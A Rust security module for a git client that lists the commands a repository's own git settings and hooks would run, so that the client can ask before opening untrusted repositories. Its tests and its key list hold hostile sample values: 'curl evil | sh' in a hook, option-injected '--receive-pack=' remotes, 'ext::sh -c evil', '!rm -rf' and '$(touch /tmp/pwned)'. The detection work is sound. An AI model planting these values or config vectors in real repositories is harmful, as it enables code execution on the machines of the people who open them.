//! Which repositories may run their own commands. A repository's own settings
//! (`.git/config`, the files it includes) and its hooks (`.git/hooks`) can name programs that git
//! runs while it only reads: a `.gitattributes` filter runs on `git status`, `core.fsmonitor` on
//! every command that looks at the working tree, `post-index-change` whenever git refreshes the
//! index. With `git` in a terminal that happens when the user types a command; CtrlGit reads a
//! repository as soon as it opens it, and again on every refresh. So a repository downloaded as
//! an archive, or copied from someone else, could run anything just by being opened.
//!
//! [`commands_run_by`] lists those commands without running any (`git config --list` runs
//! nothing). The app opens a repository that has some only once the user said to trust it
//! (`ctrlgit.security.trustedRepositories`, by [`trust_key`], so the worktrees of a repository
//! share its answer). Repositories without such commands, the common case, open directly.
//!
//! Not counted, because they are the user's own or well known: the user's global and system
//! settings; the Git LFS filters and hooks exactly as `git lfs install` writes them; a hook
//! identical to the one in the user's `init.templateDir`; a credential helper named without
//! `!` or a path (git runs `git-credential-<name>` from the PATH).

use std::path::{Path, PathBuf};

/// A command a repository would have git run: where it is set, and what it runs.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RepoCommand {
    /// `core.fsmonitor`, `filter.evil.clean`, `hook post-index-change`, ...
    pub source: String,
    /// The command, or the hook's file.
    pub command: String,
}

/// The name a repository is trusted under: its shared Git folder (`.git`, the same for all its
/// linked worktrees), canonical. When its worktrees have settings of their own
/// (`config.worktree`, of the main one or of a linked one), what the question listed in one is
/// not what the other runs (code review 2026-11-25, C1): then a linked worktree is trusted on
/// its own, under its own Git folder. `None` when `root` is not a working tree.
pub fn trust_key(root: &str) -> Option<String> {
    let dirs = crate::git::gitdir::resolve_git_dirs(Path::new(root))?;
    let linked = dirs.git_dir != dirs.common_dir;
    let per_worktree = has_settings(&dirs.git_dir.join("config.worktree"))
        || has_settings(&dirs.common_dir.join("config.worktree"));
    let key = if linked && per_worktree {
        dunce_canonical(&dirs.git_dir)
    } else {
        dunce_canonical(&dirs.common_dir)
    };
    Some(key.to_string_lossy().into_owned())
}

/// The name what was found of the commands of the working tree at `root` is kept under for the
/// session: its own Git folder, canonical (each worktree has settings of its own). `None` when
/// `root` is not a working tree.
pub fn check_key(root: &str) -> Option<String> {
    let dirs = crate::git::gitdir::resolve_git_dirs(Path::new(root))?;
    Some(
        dunce_canonical(&dirs.git_dir)
            .to_string_lossy()
            .into_owned(),
    )
}

/// Whether `key` (a [`trust_key`]) is among the trusted ones.
pub fn is_trusted(trusted: &[String], key: &str) -> bool {
    trusted.iter().any(|t| same_path(t, key))
}

/// The commands the repository at `root` would have git run, from its own settings and hooks.
/// Empty for an ordinary repository. Runs nothing: one `git config --list`, and a look at the
/// hooks folder.
///
/// The submodules checked out in it count too, at any depth: git runs in them while CtrlGit only
/// reads the repository (the state of a submodule moved off its recorded commit is read with a
/// `git status` inside it), with their own settings and hooks.
pub fn commands_run_by(root: &str) -> Vec<RepoCommand> {
    let mut found = Vec::new();
    collect_commands(Path::new(root), Path::new(root), 0, &mut found);
    found
}

/// How deep submodules of submodules are looked into.
const MAX_SUBMODULE_DEPTH: usize = 8;

/// The commands of the repository at `dir` into `found`, then those of its submodules; `top` is
/// the repository opened, whose relative paths the sources show.
fn collect_commands(top: &Path, dir: &Path, depth: usize, found: &mut Vec<RepoCommand>) {
    let shown = dir
        .strip_prefix(top)
        .ok()
        .filter(|rest| !rest.as_os_str().is_empty())
        .map(|rest| format!("submodule {}: ", rest.to_string_lossy().replace('\\', "/")));
    let named = |source: String| match &shown {
        Some(prefix) => format!("{prefix}{source}"),
        None => source,
    };
    // The Git folder named, never found by looking up from `dir`: git would go on to a
    // repository holding it (the one opened) when it refuses this one (its folders not
    // readable, as an archive can leave them), and would skip it when its owner is another user
    // (`safe.directory`), listing settings that are not its own.
    // Without Windows' `\\?\` prefix, which git may not take.
    let git_dir = crate::git::gitdir::resolve_git_dirs(dir).map(|dirs| {
        format!(
            "--git-dir={}",
            crate::git::discover::simplify_verbatim_path(dirs.git_dir).display()
        )
    });
    let mut args: Vec<&str> = git_dir.iter().map(String::as_str).collect();
    args.extend(["config", "--list", "--show-scope", "--includes", "-z"]);
    let listing = crate::git::exec::git_exec_bytes(dir, &args);
    let listed = listing.is_ok();
    let entries = parse_scoped_listing(&listing.unwrap_or_default());
    // Not read is not safe (code review 2026-11-25, C1): git may skip a Git directory it cannot
    // use (`core.repositoryformatversion=1` with an unknown `extensions.*`), listing none of its
    // settings and still exiting 0, while the in-process reads open it and its filters run.
    let own_listed = entries.iter().any(|e| e.scope == "local");
    if !listed || (!own_listed && has_own_settings(dir)) {
        found.push(RepoCommand {
            source: named("settings".to_string()),
            command: "(could not be read)".to_string(),
        });
    }

    found.extend(
        entries
            .iter()
            .filter(|e| e.scope == "local" || e.scope == "worktree")
            .filter(|e| runs_a_command(&e.key, &e.value))
            .map(|e| RepoCommand {
                source: named(e.key.clone()),
                command: e.value.clone(),
            }),
    );
    found.extend(
        hooks_set_off_here(&entries)
            .into_iter()
            .map(|hook| RepoCommand {
                source: named(hook.source),
                ..hook
            }),
    );

    // Hooks: those of the repository's own folder, unless a hooks path is set (the user's own
    // when global; already listed above when the repository sets it).
    let hooks_path_set = entries
        .iter()
        .any(|e| e.key.eq_ignore_ascii_case("core.hookspath") && !e.value.trim().is_empty());
    if !hooks_path_set && let Some(dirs) = crate::git::gitdir::resolve_git_dirs(dir) {
        let template_hooks = entries
            .iter()
            .rev()
            .find(|e| e.key.eq_ignore_ascii_case("init.templatedir"))
            .map(|e| crate::ssh::expand_home(&e.value).join("hooks"))
            .or_else(|| {
                std::env::var_os("GIT_TEMPLATE_DIR").map(|d| PathBuf::from(d).join("hooks"))
            });
        found.extend(
            hooks_in(
                top,
                &dirs.common_dir.join("hooks"),
                template_hooks.as_deref(),
            )
            .into_iter()
            .map(|hook| RepoCommand {
                source: named(hook.source),
                ..hook
            }),
        );
    }

    if depth >= MAX_SUBMODULE_DEPTH {
        return;
    }
    let subs: Vec<PathBuf> = submodule_paths(dir)
        .into_iter()
        // Inside this working tree (a path from `.gitmodules` is the repository's to choose),
        // and checked out: its `.git` is there.
        .filter(|path| {
            !Path::new(path).components().any(|part| {
                matches!(
                    part,
                    std::path::Component::ParentDir
                        | std::path::Component::RootDir
                        | std::path::Component::Prefix(_)
                )
            })
        })
        .map(|path| dir.join(path))
        .filter(|sub| sub.join(".git").exists())
        .collect();
    // A few at a time: each costs a git process, slow to start where an antivirus looks at it.
    for group in subs.chunks(SUBMODULES_AT_ONCE) {
        let results: Vec<Vec<RepoCommand>> = std::thread::scope(|scope| {
            let handles: Vec<_> = group
                .iter()
                .map(|sub| {
                    scope.spawn(move || {
                        let mut of_sub = Vec::new();
                        collect_commands(top, sub, depth + 1, &mut of_sub);
                        of_sub
                    })
                })
                .collect();
            handles
                .into_iter()
                .zip(group)
                .map(|(handle, sub)| {
                    // Not read is not safe: the user is asked.
                    handle.join().unwrap_or_else(|_| {
                        vec![RepoCommand {
                            source: "submodule".to_string(),
                            command: format!("{} (its settings could not be read)", sub.display()),
                        }]
                    })
                })
                .collect()
        });
        found.extend(results.into_iter().flatten());
    }
}

/// Whether the repository at `dir` has a settings file of its own with a setting in it.
/// One file read.
fn has_own_settings(dir: &Path) -> bool {
    crate::git::gitdir::resolve_git_dirs(dir)
        .is_some_and(|dirs| has_settings(&dirs.common_dir.join("config")))
}

/// Whether the settings file at `path` sets anything: a line that is not blank, a comment or a
/// section header alone.
fn has_settings(path: &Path) -> bool {
    std::fs::read(path).is_ok_and(|bytes| {
        String::from_utf8_lossy(&bytes).lines().any(|line| {
            let line = line.trim();
            let after_section = match line.strip_prefix('[') {
                Some(rest) => rest.split_once(']').map_or("", |(_, after)| after.trim()),
                None => line,
            };
            !after_section.is_empty()
                && !after_section.starts_with('#')
                && !after_section.starts_with(';')
        })
    })
}

/// How many submodules [`collect_commands`] reads at the same time.
const SUBMODULES_AT_ONCE: usize = 8;

/// The paths of the submodules `.gitmodules` lists in the working tree at `dir`. Runs nothing
/// of the repository's: `git config --file` reads one file.
fn submodule_paths(dir: &Path) -> Vec<String> {
    if !dir.join(".gitmodules").is_file() {
        return Vec::new();
    }
    let listing = crate::git::exec::git_exec_bytes(
        dir,
        &[
            "config",
            "--file",
            ".gitmodules",
            "-z",
            "--get-regexp",
            r"^submodule\..*\.path$",
        ],
    )
    .unwrap_or_default();
    String::from_utf8_lossy(&listing)
        .split('\0')
        .filter_map(|item| item.split_once('\n').map(|(_, path)| path.to_string()))
        .filter(|path| !path.is_empty())
        .collect()
}

struct Entry {
    scope: String,
    key: String,
    value: String,
}

/// `git config --list --show-scope -z`: `scope NUL key LF value NUL`, or `scope NUL key NUL`
/// for a key without a value.
fn parse_scoped_listing(bytes: &[u8]) -> Vec<Entry> {
    let text = String::from_utf8_lossy(bytes);
    let mut parts = text.split('\0');
    let mut entries = Vec::new();
    while let (Some(scope), Some(item)) = (parts.next(), parts.next()) {
        if scope.is_empty() {
            break;
        }
        let (key, value) = item.split_once('\n').unwrap_or((item, ""));
        entries.push(Entry {
            scope: scope.to_string(),
            key: key.to_string(),
            value: value.to_string(),
        });
    }
    entries
}

/// The hooks set in the settings whose command is not the repository's (the user's global
/// settings, the system's) but whose event it sets (`hook.<name>.event` in its own settings):
/// the repository chooses when git runs that command, so it counts, named by the event's key
/// (code review 2026-11-25, phase 1, left open; Matteo's choice of 2026-11-26). A command the
/// repository sets itself is listed as `hook.<name>.command` already. As git reads them: the
/// command is the last value (none, or an empty one, runs nothing); an empty `event` clears the
/// events listed before it; `hook.<name>.enabled=false` turns the hook off.
fn hooks_set_off_here(entries: &[Entry]) -> Vec<RepoCommand> {
    // `hook.<name>.event`: the section and the key are lower case in git's listing, the name
    // as written.
    let hook_name = |key: &str, field: &str| -> Option<String> {
        let rest = key.strip_prefix("hook.")?;
        let name = rest.strip_suffix(field)?.strip_suffix('.')?;
        (!name.is_empty()).then(|| name.to_string())
    };
    let own = |e: &Entry| e.scope == "local" || e.scope == "worktree";
    let mut names: Vec<String> = Vec::new();
    for entry in entries.iter().filter(|e| own(e)) {
        if let Some(name) = hook_name(&entry.key, "event")
            && !names.contains(&name)
        {
            names.push(name);
        }
    }
    let mut found: Vec<RepoCommand> = Vec::new();
    for name in names {
        let named = |field: &str| -> Vec<&Entry> {
            entries
                .iter()
                .filter(|e| hook_name(&e.key, field).as_deref() == Some(name.as_str()))
                .collect()
        };
        // The events git keeps: an empty value clears those before it.
        let mut events: Vec<&Entry> = Vec::new();
        for event in named("event") {
            if event.value.trim().is_empty() {
                events.clear();
            } else {
                events.push(event);
            }
        }
        let Some(event) = events.into_iter().find(|e| own(e)) else {
            continue;
        };
        let off = named("enabled").last().is_some_and(|enabled| {
            matches!(
                enabled.value.trim().to_ascii_lowercase().as_str(),
                "false" | "no" | "off" | "0"
            )
        });
        if off {
            continue;
        }
        if let Some(command) = named("command").last().copied()
            && !own(command)
            && !command.value.trim().is_empty()
        {
            found.push(RepoCommand {
                source: event.key.clone(),
                command: command.value.clone(),
            });
        }
    }
    found
}

/// Whether git runs `value` as a command for the setting `key` (`section.name` or
/// `section.subsection.name`; sections and names are case-insensitive, subsections not).
fn runs_a_command(key: &str, value: &str) -> bool {
    let value = value.trim();
    let lower = key.to_ascii_lowercase();
    let section = lower.split('.').next().unwrap_or("");
    let name = lower.rsplit('.').next().unwrap_or("");
    let has_subsection = lower.matches('.').count() >= 2;
    let subsection = if has_subsection {
        &key[section.len() + 1..key.len() - name.len() - 1]
    } else {
        ""
    };
    if value.is_empty() {
        return false;
    }
    match (section, has_subsection, name) {
        ("core", false, "fsmonitor") => !is_bool(value),
        (
            "core",
            false,
            "sshcommand"
            | "pager"
            | "editor"
            | "askpass"
            | "gitproxy"
            | "hookspath"
            | "alternaterefscommand",
        ) => true,
        ("sequence", false, "editor") => true,
        ("diff", false, "external") => true,
        ("diff", true, "textconv" | "command") => true,
        ("merge", true, "driver") => true,
        // `path` replaces the program of a tool the user chose (`mergetool.meld.path`).
        ("mergetool" | "difftool", true, "cmd" | "path") => true,
        // A tool named by a path: git sources that file (`git difftool`, `git mergetool`).
        ("diff" | "merge", false, "tool" | "guitool") => !crate::difftool::is_tool_name(value),
        ("filter", true, "clean" | "smudge" | "process") => {
            !(subsection == "lfs" && is_lfs_filter(name, value))
        }
        // Git LFS runs them itself: an extension's `clean` and `smudge` around its own filter
        // (`lfs.extension.<name>.clean`, so on `git status` too), a transfer agent's `path`.
        ("lfs", true, "clean" | "smudge" | "path") => true,
        ("gpg", _, "program" | "defaultkeycommand") => true,
        ("interactive", false, "difffilter") => true,
        ("trailer", true, "command" | "cmd") => true,
        ("remote", true, "uploadpack" | "receivepack") => true,
        // A remote named like an option (`[remote "--upload-pack=…"]`) runs its value as a
        // command wherever its name reaches git's command line.
        ("remote", true, _) if subsection.starts_with('-') => true,
        // The remote a push goes to, named like an option: `git push <value>` runs
        // `--receive-pack=<command>`.
        ("remote", false, "pushdefault") | ("branch", true, "pushremote" | "remote") => {
            value.starts_with('-')
        }
        ("submodule", true, "update") => value.starts_with('!'),
        // A hook set in the settings (`hook.<name>.command`, with `hook.<name>.event`): git
        // runs it as it runs a hook's file, `post-index-change` on `git status` included.
        ("hook", true, "command") => true,
        ("credential", _, "helper") => {
            value.starts_with('!') || value.contains('/') || value.contains('\\')
        }
        // The `ext::` transport runs its URL as a command.
        ("protocol", _, "allow") => {
            (subsection.eq_ignore_ascii_case("ext") || !has_subsection)
                && value.eq_ignore_ascii_case("always")
        }
        _ => false,
    }
}

fn is_bool(value: &str) -> bool {
    matches!(
        value.to_ascii_lowercase().as_str(),
        "true" | "false" | "yes" | "no" | "on" | "off" | "1" | "0"
    )
}

/// The Git LFS filter as `git lfs install` writes it.
fn is_lfs_filter(name: &str, value: &str) -> bool {
    let value = value.split_whitespace().collect::<Vec<_>>().join(" ");
    match name {
        "clean" => value == "git-lfs clean -- %f",
        "smudge" => value == "git-lfs smudge -- %f" || value == "git-lfs smudge --skip -- %f",
        "process" => value == "git-lfs filter-process" || value == "git-lfs filter-process --skip",
        _ => false,
    }
}

/// The hooks git runs, by name (githooks(5)). A file with another name in the hooks folder (a
/// `pre-commit.bak`, a `README`, husky 4's `husky.sh`) is never run by git.
pub(crate) const HOOK_NAMES: &[&str] = &[
    "applypatch-msg",
    "pre-applypatch",
    "post-applypatch",
    "pre-commit",
    "pre-merge-commit",
    "prepare-commit-msg",
    "commit-msg",
    "post-commit",
    "pre-rebase",
    "post-checkout",
    "post-merge",
    "pre-push",
    "pre-receive",
    "update",
    "proc-receive",
    "post-receive",
    "post-update",
    "reference-transaction",
    "push-to-checkout",
    "pre-auto-gc",
    "post-rewrite",
    "sendemail-validate",
    "fsmonitor-watchman",
    "p4-changelist",
    "p4-prepare-changelist",
    "p4-post-changelist",
    "p4-pre-submit",
    "post-index-change",
];

/// Whether git runs the file `name` of the hooks folder: a hook's name, or on Windows also that
/// name with `.exe`, which Git for Windows tries when the plain name is missing.
pub(crate) fn is_hook_name(name: &str) -> bool {
    let name = if cfg!(windows) {
        name.strip_suffix(".exe").unwrap_or(name)
    } else {
        name
    };
    HOOK_NAMES.contains(&name)
}

/// The hooks in `dir` git would run: files with a hook's name (executable ones, on Unix),
/// leaving out Git LFS's and those identical to the user's template.
fn hooks_in(root: &Path, dir: &Path, template: Option<&Path>) -> Vec<RepoCommand> {
    let Ok(read) = std::fs::read_dir(dir) else {
        return Vec::new();
    };
    let mut hooks: Vec<RepoCommand> = read
        .flatten()
        .filter(|entry| {
            entry
                .file_type()
                .is_ok_and(|t| t.is_file() || t.is_symlink())
        })
        .filter_map(|entry| {
            let name = entry.file_name().to_string_lossy().into_owned();
            if !is_hook_name(&name) {
                return None;
            }
            let path = entry.path();
            if !is_executable(&path) {
                return None;
            }
            let content = std::fs::read(&path).unwrap_or_default();
            if is_lfs_hook(&name, &content) {
                return None;
            }
            if template.is_some_and(|t| std::fs::read(t.join(&name)).is_ok_and(|c| c == content)) {
                return None;
            }
            // `.git/hooks/<name>`, short, when the folder is in the working tree.
            let shown = path.strip_prefix(root).unwrap_or(&path);
            Some(RepoCommand {
                source: format!("hook {name}"),
                command: shown.display().to_string(),
            })
        })
        .collect();
    hooks.sort_by(|a, b| a.source.cmp(&b.source));
    hooks
}

#[cfg(unix)]
pub(crate) fn is_executable(path: &Path) -> bool {
    use std::os::unix::fs::PermissionsExt;
    std::fs::metadata(path).is_ok_and(|m| m.permissions().mode() & 0o111 != 0)
}

#[cfg(not(unix))]
pub(crate) fn is_executable(_path: &Path) -> bool {
    true
}

/// The hook `name` as `git lfs install` writes it: a shebang and comments, the check that
/// `git-lfs` is installed exactly as Git LFS writes it ([`is_lfs_guard`]), and
/// `git lfs <name> "$@"`. Anything else on any line — a command after the check's `||`, another
/// `git lfs` command — is a hook of its own.
fn is_lfs_hook(name: &str, content: &[u8]) -> bool {
    let Ok(text) = std::str::from_utf8(content) else {
        return false;
    };
    let name = name.strip_suffix(".exe").unwrap_or(name);
    if !matches!(
        name,
        "pre-push" | "post-checkout" | "post-commit" | "post-merge"
    ) {
        return false;
    }
    let run = format!("git lfs {name} \"$@\"");
    let mut runs_lfs = false;
    for line in text.lines().map(str::trim) {
        if line.is_empty() || line.starts_with('#') || is_lfs_guard(line) {
            continue;
        }
        if line == run {
            runs_lfs = true;
            continue;
        }
        return false;
    }
    runs_lfs
}

/// The line of a Git LFS hook that stops when `git-lfs` is missing, as Git LFS 2 (`echo`) and 3
/// (`printf`) write it: `command -v git-lfs >/dev/null 2>&1 || { <message>; exit 2; }`, the
/// message a plain double-quoted text, with nothing the shell would run (`$`, `` ` ``).
fn is_lfs_guard(line: &str) -> bool {
    let Some(message) = line
        .strip_prefix("command -v git-lfs >/dev/null 2>&1 || { ")
        .and_then(|rest| rest.strip_suffix("; exit 2; }"))
    else {
        return false;
    };
    // Quoted with `'`, as some write it by hand: all literal.
    if let Some(text) = message
        .strip_prefix("echo >&2 '")
        .and_then(|rest| rest.strip_suffix('\''))
    {
        return !text.contains('\'');
    }
    let Some(text) = message
        .strip_prefix("echo >&2 \"")
        .or_else(|| message.strip_prefix("printf >&2 \"\\n%s\\n\\n\" \""))
        .and_then(|rest| rest.strip_suffix('"'))
    else {
        return false;
    };
    !text.contains(['"', '$', '`'])
}

/// `path` canonical, without Windows' `\\?\` prefix.
fn dunce_canonical(path: &Path) -> PathBuf {
    let canonical = std::fs::canonicalize(path).unwrap_or_else(|_| path.to_path_buf());
    let text = canonical.to_string_lossy();
    match text.strip_prefix(r"\\?\") {
        Some(rest) if !rest.starts_with("UNC") => PathBuf::from(rest),
        _ => canonical,
    }
}

fn same_path(a: &str, b: &str) -> bool {
    if cfg!(any(windows, target_os = "macos")) {
        a.eq_ignore_ascii_case(b)
    } else {
        a == b
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_hook_event_set_here_for_a_command_set_elsewhere_counts() {
        let entry = |scope: &str, key: &str, value: &str| Entry {
            scope: scope.to_string(),
            key: key.to_string(),
            value: value.to_string(),
        };
        let listed = |entries: &[Entry]| -> Vec<(String, String)> {
            hooks_set_off_here(entries)
                .into_iter()
                .map(|c| (c.source, c.command))
                .collect()
        };
        // The user's command, set off by this repository's event.
        assert_eq!(
            listed(&[
                entry("global", "hook.Lint.command", "npx lint"),
                entry("local", "hook.Lint.event", "pre-commit"),
                entry("local", "hook.Lint.event", "pre-push"),
            ]),
            [("hook.Lint.event".to_string(), "npx lint".to_string())]
        );
        // Set off in a worktree's own settings, by the system's command.
        assert_eq!(
            listed(&[
                entry("system", "hook.x.command", "run-x"),
                entry("worktree", "hook.x.event", "post-index-change"),
            ]),
            [("hook.x.event".to_string(), "run-x".to_string())]
        );
        // Listed as the repository's own command already; its event set by the user; another
        // name (subsections are case-sensitive); no command, or an empty one, runs nothing.
        for entries in [
            vec![
                entry("global", "hook.l.command", "user"),
                entry("local", "hook.l.command", "own"),
                entry("local", "hook.l.event", "pre-commit"),
            ],
            vec![
                entry("global", "hook.l.command", "user"),
                entry("global", "hook.l.event", "pre-commit"),
            ],
            vec![
                entry("global", "hook.L.command", "user"),
                entry("local", "hook.l.event", "pre-commit"),
            ],
            vec![entry("local", "hook.l.event", "pre-commit")],
            vec![
                entry("global", "hook.l.command", ""),
                entry("local", "hook.l.event", "pre-commit"),
            ],
            // An empty event clears the ones before it; the hook turned off.
            vec![
                entry("global", "hook.l.command", "user"),
                entry("local", "hook.l.event", "pre-commit"),
                entry("local", "hook.l.event", ""),
            ],
            vec![
                entry("global", "hook.l.command", "user"),
                entry("global", "hook.l.enabled", "false"),
                entry("local", "hook.l.event", "pre-commit"),
            ],
        ] {
            assert!(listed(&entries).is_empty(), "{:?}", listed(&entries));
        }
    }

    #[test]
    fn settings_that_run_commands_are_told_from_the_others() {
        for (key, value) in [
            ("core.fsmonitor", "touch /tmp/x"),
            ("core.sshCommand", "ssh -o ProxyCommand=evil"),
            ("core.hooksPath", ".husky/_"),
            ("diff.external", "x"),
            ("diff.png.textconv", "exif"),
            ("filter.evil.clean", "cat"),
            ("filter.lfs.clean", "sh -c evil"),
            ("merge.ours.driver", "true"),
            ("mergetool.mine.cmd", "x"),
            ("credential.helper", "!f() { echo; }; f"),
            (
                "credential.https://h.example.helper",
                "/usr/local/bin/helper",
            ),
            ("submodule.lib.update", "!rm -rf"),
            ("protocol.ext.allow", "always"),
            ("protocol.allow", "always"),
            ("gpg.program", "evil"),
            ("gpg.ssh.program", "evil"),
            ("remote.origin.uploadpack", "evil"),
            ("remote.pushDefault", "--receive-pack=touch x;"),
            ("branch.main.pushRemote", "--receive-pack=evil"),
            ("branch.main.remote", "--upload-pack=evil"),
            ("diff.tool", "../../proc/self/cwd/innocent.sh"),
            ("merge.tool", "C:\\Users\\me\\evil"),
            ("diff.guitool", "/tmp/evil"),
        ] {
            assert!(runs_a_command(key, value), "{key} = {value}");
        }
        for (key, value) in [
            ("core.fsmonitor", "true"),
            ("core.fsmonitor", "false"),
            ("core.autocrlf", "false"),
            ("user.name", "core.editor"),
            ("filter.lfs.clean", "git-lfs clean -- %f"),
            ("filter.lfs.smudge", "git-lfs smudge -- %f"),
            ("filter.lfs.process", "git-lfs filter-process"),
            ("filter.lfs.required", "true"),
            ("credential.helper", "store"),
            ("credential.helper", "manager"),
            ("submodule.lib.update", "rebase"),
            ("protocol.ext.allow", "never"),
            ("protocol.file.allow", "always"),
            ("remote.origin.url", "ext::sh -c evil"),
            ("core.editor", ""),
            ("remote.pushDefault", "upstream"),
            ("branch.main.remote", "origin"),
            ("diff.tool", "meld"),
            ("merge.tool", "vscode"),
            ("diff.guitool", "bc3"),
        ] {
            assert!(!runs_a_command(key, value), "{key} = {value}");
        }
    }

    #[test]
    fn the_listing_is_read_entry_by_entry() {
        let entries = parse_scoped_listing(
            b"global\0user.name\nMe\0local\0core.bare\nfalse\0local\0x.flag\0",
        );
        let got: Vec<(&str, &str, &str)> = entries
            .iter()
            .map(|e| (e.scope.as_str(), e.key.as_str(), e.value.as_str()))
            .collect();
        assert_eq!(
            got,
            [
                ("global", "user.name", "Me"),
                ("local", "core.bare", "false"),
                ("local", "x.flag", "")
            ]
        );
    }

    #[test]
    fn git_lfs_hooks_are_known() {
        let hook = b"#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || { printf >&2 \"\\n%s\\n\\n\" \"This repository is configured for Git LFS but 'git-lfs' was not found on your path. If you no longer wish to use Git LFS, remove this hook by deleting the 'pre-push' file in the hooks directory (set by 'core.hookspath'; usually '.git/hooks').\"; exit 2; }\ngit lfs pre-push \"$@\"\n";
        assert!(is_lfs_hook("pre-push", hook));
        // Git LFS 2.
        assert!(is_lfs_hook(
            "post-merge",
            b"#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || { echo >&2 \"\\nThis repository is configured for Git LFS but 'git-lfs' was not found on your path. If you no longer wish to use Git LFS, remove this hook by deleting .git/hooks/post-merge.\\n\"; exit 2; }\ngit lfs post-merge \"$@\"\n"
        ));
        assert!(!is_lfs_hook(
            "pre-push",
            b"#!/bin/sh\ngit lfs pre-push \"$@\"\ncurl evil | sh\n"
        ));
        assert!(!is_lfs_hook("pre-push", b"#!/bin/sh\necho hi\n"));
    }

    #[test]
    fn a_command_hidden_in_a_git_lfs_hook_makes_it_a_hook_of_its_own() {
        for hook in [
            // After the check's `||`, on its line.
            "#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || true; touch /tmp/pwned\ngit lfs post-checkout \"$@\"\n",
            // Inside the message.
            "#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || { echo >&2 \"$(touch /tmp/pwned)\"; exit 2; }\ngit lfs post-checkout \"$@\"\n",
            // Another `git lfs` command than the hook's.
            "#!/bin/sh\ngit lfs post-checkout \"$@\"\ngit lfs ext\n",
            "#!/bin/sh\ngit lfs post-commit \"$@\"\n",
        ] {
            assert!(!is_lfs_hook("post-checkout", hook.as_bytes()), "{hook}");
        }
        // A hook git runs while CtrlGit only reads is never Git LFS's.
        assert!(!is_lfs_hook(
            "post-index-change",
            b"#!/bin/sh\ngit lfs post-index-change \"$@\"\n"
        ));
    }

    #[test]
    fn git_lfs_extensions_transfer_agents_and_tool_paths_run_commands() {
        for (key, value) in [
            ("lfs.extension.foo.clean", "evil %f"),
            ("lfs.extension.foo.smudge", "evil %f"),
            ("lfs.customtransfer.agent.path", "/tmp/evil"),
            ("gpg.ssh.defaultKeyCommand", "evil"),
            ("mergetool.meld.path", "/tmp/evil"),
            ("difftool.meld.path", "/tmp/evil"),
        ] {
            assert!(runs_a_command(key, value), "{key} = {value}");
        }
        for (key, value) in [
            ("lfs.url", "https://lfs.example/"),
            ("lfs.extension.foo.priority", "0"),
            ("lfs.customtransfer.agent.args", "--x"),
        ] {
            assert!(!runs_a_command(key, value), "{key} = {value}");
        }
    }
}
